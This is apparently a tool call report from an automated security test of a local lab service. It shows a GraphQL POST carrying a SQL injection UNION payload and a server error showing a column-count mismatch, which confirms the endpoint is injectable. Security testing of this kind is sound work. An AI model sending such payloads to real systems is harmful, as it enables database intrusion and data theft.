# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: sqli_union_col2
- **Call ID**: 3IiZk6tSI4FCmVw01cy1GzMlNZ2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (305 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 74

{"query":"{ jobs(jobType: \"normal' UNION SELECT 1,2-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 137ns, connect: 284.552µs, server: 4.381838ms, total: 5.270239ms
[info] response: HTTP/1.1 200 OK (body size: 186)
[info] response packet [size:312] saved to /home/djx/yakit-projects/temp/http-response-4131338671.txt
[info] response packet (312 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 07:58:09 GMT
server: uvicorn
content-type: application/json
Content-Length: 186

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 3}], "path": ["jobs"]}]}
``````````

## STDERR

(empty)
